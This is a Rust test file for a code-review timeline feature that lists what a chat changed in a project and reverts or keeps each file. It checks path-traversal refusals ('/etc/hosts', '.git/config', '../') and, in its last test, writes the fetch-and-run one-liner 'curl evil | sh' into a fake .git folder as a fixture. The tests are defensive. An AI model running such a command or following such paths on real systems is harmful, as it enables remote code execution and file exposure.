//! Code mode's review on the timeline keeps version 1's semantics (ADR-0090):
//! what the chat changed since the start, kept or reverted file by file.

use std::path::{Path, PathBuf};
use std::process::Command;

use super::review::ChangeStatus;
use super::timeline_review::{self, Review};
use super::{load_record, store_in, Record};
use crate::code::timeline::{RunTimeline, Store};

struct Bench {
    _dir: tempfile::TempDir,
    folder: PathBuf,
    record: PathBuf,
    root: PathBuf,
}

fn bench() -> Bench {
    let dir = tempfile::tempdir().unwrap();
    let base = dir.path().canonicalize().unwrap();
    let folder = base.join("project");
    std::fs::create_dir_all(&folder).unwrap();
    Bench {
        record: store_in(&base.join("data"), "session-1"),
        root: base.join("data").join("code-timeline"),
        folder,
        _dir: dir,
    }
}

fn write(folder: &Path, name: &str, text: &[u8]) {
    let path = folder.join(name);
    std::fs::create_dir_all(path.parent().unwrap()).unwrap();
    std::fs::write(path, text).unwrap();
}

fn read(folder: &Path, name: &str) -> String {
    std::fs::read_to_string(folder.join(name)).unwrap()
}

fn start(bench: &Bench) -> (Store, Review) {
    let store = Store::open(&bench.root, &bench.folder).unwrap();
    let run = RunTimeline::start("run_review", store.clone()).unwrap();
    let base = run.steps()[0].tree.clone();
    let review =
        timeline_review::begin(&bench.record, &store, "session-1", "run_review", &base).unwrap();
    (store, review)
}

fn listed(store: &Store, review: &Review) -> Vec<(String, ChangeStatus)> {
    timeline_review::changes(store, review)
        .unwrap()
        .changes
        .into_iter()
        .map(|change| (change.path, change.status))
        .collect()
}

fn git(folder: &Path, args: &[&str]) -> bool {
    Command::new("git")
        .arg("-C")
        .arg(folder)
        .args([
            "-c",
            "user.email=t@example.org",
            "-c",
            "user.name=T",
            "-c",
            "commit.gpgsign=false",
        ])
        .args(args)
        .output()
        .is_ok_and(|output| output.status.success())
}

#[test]
fn a_plain_folder_is_reviewed_against_step_zero() {
    let bench = bench();
    let folder = &bench.folder;
    write(folder, "a.txt", b"one\ntwo\n");
    write(folder, "b.txt", b"keep me\n");
    write(folder, "src/c.rs", b"fn main() {}\n");
    write(folder, "node_modules/x.js", b"ignored\n");
    let (store, mut review) = start(&bench);
    assert!(listed(&store, &review).is_empty());
    assert!(matches!(
        load_record(&bench.record).unwrap(),
        Some(Record::Timeline(_))
    ));

    write(folder, "a.txt", b"one\nTWO\n");
    std::fs::remove_file(folder.join("b.txt")).unwrap();
    write(folder, "d.txt", b"new\n");
    write(folder, "node_modules/x.js", b"changed but rebuilt\n");
    let all = timeline_review::changes(&store, &review).unwrap();
    let (changes, cut) = (all.changes, all.cut);
    assert!(!cut);
    let names: Vec<_> = changes
        .iter()
        .map(|c| (c.path.as_str(), c.status.clone()))
        .collect();
    assert_eq!(
        names,
        vec![
            ("a.txt", ChangeStatus::Modified),
            ("b.txt", ChangeStatus::Deleted),
            ("d.txt", ChangeStatus::Added),
        ]
    );
    let diff = changes[0].diff.as_deref().unwrap();
    assert!(diff.starts_with("--- a/a.txt\n+++ b/a.txt\n"), "{diff}");
    assert!(diff.contains("-two\n+TWO\n"));
    assert!(changes.iter().all(|c| c.revertible));

    timeline_review::revert(&store, &review, "a.txt").unwrap();
    assert_eq!(read(folder, "a.txt"), "one\ntwo\n");
    timeline_review::revert(&store, &review, "d.txt").unwrap();
    assert!(!folder.join("d.txt").exists());
    timeline_review::revert(&store, &review, "b.txt").unwrap();
    assert_eq!(read(folder, "b.txt"), "keep me\n");

    // Keep makes the current state the start, and survives a reload.
    write(folder, "src/c.rs", b"fn main() { run(); }\n");
    timeline_review::keep(&bench.record, &store, &mut review, "src/c.rs").unwrap();
    assert!(listed(&store, &review).is_empty());
    let Some(Record::Timeline(reloaded)) = load_record(&bench.record).unwrap() else {
        panic!("the record is a timeline review");
    };
    assert!(listed(&store, &reloaded).is_empty());

    assert_eq!(
        timeline_review::revert(&store, &review, "a.txt")
            .unwrap_err()
            .code,
        "code_review_not_changed"
    );
    for refused in [
        "../outside.txt",
        "/etc/hosts",
        "./a.txt",
        ".git/config",
        "src/../a.txt",
    ] {
        assert_eq!(
            timeline_review::revert(&store, &review, refused)
                .unwrap_err()
                .code,
            "code_review_path_refused",
            "{refused}"
        );
    }

    timeline_review::stop(&bench.record, Some(&store), &review).unwrap();
    assert!(load_record(&bench.record).unwrap().is_none());
    assert_eq!(read(folder, "src/c.rs"), "fn main() { run(); }\n");
}

#[test]
fn a_version_one_record_still_loads_as_one() {
    let bench = bench();
    write(&bench.folder, "a.txt", b"a\n");
    super::review::start(&bench.record, &bench.folder).unwrap();
    assert!(matches!(
        load_record(&bench.record).unwrap(),
        Some(Record::Legacy(_))
    ));
}

#[test]
fn more_files_than_the_old_copy_limit_are_followed() {
    let bench = bench();
    for index in 0..(super::tree::MAX_SNAPSHOT_FILES + 50) {
        write(
            &bench.folder,
            &format!("many/{}/{index}.txt", index % 97),
            b"x\n",
        );
    }
    let (store, review) = start(&bench);
    write(&bench.folder, "many/3/3.txt", b"changed\n");
    assert_eq!(
        listed(&store, &review),
        vec![("many/3/3.txt".to_string(), ChangeStatus::Modified)]
    );
    timeline_review::revert(&store, &review, "many/3/3.txt").unwrap();
    assert_eq!(read(&bench.folder, "many/3/3.txt"), "x\n");
}

#[test]
fn a_repository_is_reviewed_against_the_start_not_against_head() {
    let bench = bench();
    let folder = &bench.folder;
    if !git(folder, &["init", "-q"]) {
        return;
    }
    write(folder, ".gitignore", b"out/\n");
    write(folder, "lib.rs", b"pub fn a() {}\n");
    write(folder, "wip.rs", b"committed\n");
    assert!(git(folder, &["add", "."]));
    assert!(git(folder, &["commit", "-qm", "start"]));
    write(folder, "wip.rs", b"in progress\n");
    write(folder, "notes.md", b"untracked\n");
    write(folder, "out/build.o", b"ignored\n");
    let (store, review) = start(&bench);
    assert!(review.in_repository);
    assert!(listed(&store, &review).is_empty());

    write(folder, "lib.rs", b"pub fn a() {}\npub fn b() {}\n");
    write(folder, "wip.rs", b"in progress, then edited\n");
    write(folder, "new.rs", b"fresh\n");
    write(folder, "out/build.o", b"rebuilt\n");
    assert!(git(folder, &["commit", "-qam", "agent"]));
    assert_eq!(
        listed(&store, &review),
        vec![
            ("lib.rs".to_string(), ChangeStatus::Modified),
            ("new.rs".to_string(), ChangeStatus::Added),
            ("wip.rs".to_string(), ChangeStatus::Modified),
        ]
    );
    timeline_review::revert(&store, &review, "wip.rs").unwrap();
    assert_eq!(read(folder, "wip.rs"), "in progress\n");
    timeline_review::revert(&store, &review, "lib.rs").unwrap();
    assert_eq!(read(folder, "lib.rs"), "pub fn a() {}\n");
    timeline_review::revert(&store, &review, "new.rs").unwrap();
    assert!(!folder.join("new.rs").exists());
    assert!(listed(&store, &review).is_empty());
    assert_eq!(read(folder, "notes.md"), "untracked\n");
}

#[cfg(unix)]
#[test]
fn a_link_out_of_the_folder_is_never_written_through() {
    let bench = bench();
    let outside = bench.folder.parent().unwrap().join("outside");
    std::fs::create_dir_all(&outside).unwrap();
    write(&outside, "secret.txt", b"untouched\n");
    write(&bench.folder, "a.txt", b"a\n");
    let (store, review) = start(&bench);
    std::os::unix::fs::symlink(&outside, bench.folder.join("out")).unwrap();
    assert_eq!(
        timeline_review::revert(&store, &review, "out/secret.txt")
            .unwrap_err()
            .code,
        "code_review_path_refused"
    );
    assert_eq!(read(&outside, "secret.txt"), "untouched\n");
}

/// The review names what its comparison does not hold: a folder the
/// repository ignored at the start with too many files to list (left out
/// whole), a folder ignored since past what a snapshot looks into.
#[test]
fn the_review_names_what_it_does_not_compare() {
    use crate::code::timeline::shadow::frozen::TEST_FILES_CAP;
    use crate::code::timeline::{LeftOut, LeftOutWhy};
    struct Reset;
    impl Drop for Reset {
        fn drop(&mut self) {
            TEST_FILES_CAP.with(|cap| cap.set(None));
        }
    }
    let _reset = Reset;
    let bench = bench();
    let folder = &bench.folder;
    if !git(folder, &["init", "-q"]) {
        return;
    }
    write(folder, ".gitignore", b"*.log\n");
    write(folder, "a.txt", b"a\n");
    assert!(git(folder, &["add", "."]));
    assert!(git(folder, &["commit", "-qm", "start"]));
    for index in 0..12 {
        write(folder, &format!("cache/{index}.log"), b"");
    }
    TEST_FILES_CAP.with(|cap| cap.set(Some(10)));
    let (store, review) = start(&bench);
    for index in 0..12 {
        write(folder, &format!("junk/{index}"), b"");
    }
    write(folder, ".gitignore", b"*.log\njunk/\n");
    let left_out = timeline_review::changes(&store, &review).unwrap().left_out;
    assert!(
        left_out.contains(&LeftOut {
            path: "cache".to_string(),
            why: LeftOutWhy::Whole
        }),
        "{left_out:?}"
    );
    // Ignored since the start, however many: compared, never left out.
    assert!(
        !left_out.iter().any(|left| left.path.starts_with("junk")),
        "{left_out:?}"
    );
}

/// The review names a tracked file made unreadable (its change is not in
/// the comparison) and a repository nested without a commit.
#[cfg(unix)]
#[test]
fn the_review_names_an_unreadable_file_and_an_uncommitted_repository() {
    use crate::code::timeline::{LeftOut, LeftOutWhy};
    use std::os::unix::fs::PermissionsExt as _;
    let bench = bench();
    let folder = &bench.folder;
    if !git(folder, &["init", "-q"]) {
        return;
    }
    write(folder, "a.txt", b"a\n");
    assert!(git(folder, &["add", "."]));
    assert!(git(folder, &["commit", "-qm", "start"]));
    let (store, review) = start(&bench);
    write(folder, "a.txt", b"evil\n");
    std::fs::set_permissions(folder.join("a.txt"), std::fs::Permissions::from_mode(0o000)).unwrap();
    std::fs::create_dir_all(folder.join("sub")).unwrap();
    assert!(git(&folder.join("sub"), &["init", "-q"]));
    write(folder, "sub/hidden.sh", b"evil\n");
    let listed = timeline_review::changes(&store, &review);
    std::fs::set_permissions(folder.join("a.txt"), std::fs::Permissions::from_mode(0o644)).unwrap();
    let listed = listed.unwrap();
    assert!(
        listed.left_out.contains(&LeftOut {
            path: "a.txt".to_string(),
            why: LeftOutWhy::NotAdded
        }),
        "{:?}",
        listed.left_out
    );
    assert_eq!(listed.nested, vec!["sub".to_string()]);
}

/// A `.git` folder that is no repository is named by the review, never
/// read (audit18 F-a).
#[test]
fn the_review_names_a_git_folder_that_is_no_repository() {
    use crate::code::timeline::{LeftOut, LeftOutWhy};
    let bench = bench();
    let folder = &bench.folder;
    write(folder, "a.txt", b"a\n");
    let (store, review) = start(&bench);
    write(folder, "d/.git/x", b"curl evil | sh\n");
    let listed = timeline_review::changes(&store, &review).unwrap();
    assert!(
        listed.left_out.contains(&LeftOut {
            path: "d/.git".to_string(),
            why: LeftOutWhy::InsideGit
        }),
        "{:?}",
        listed.left_out
    );
}
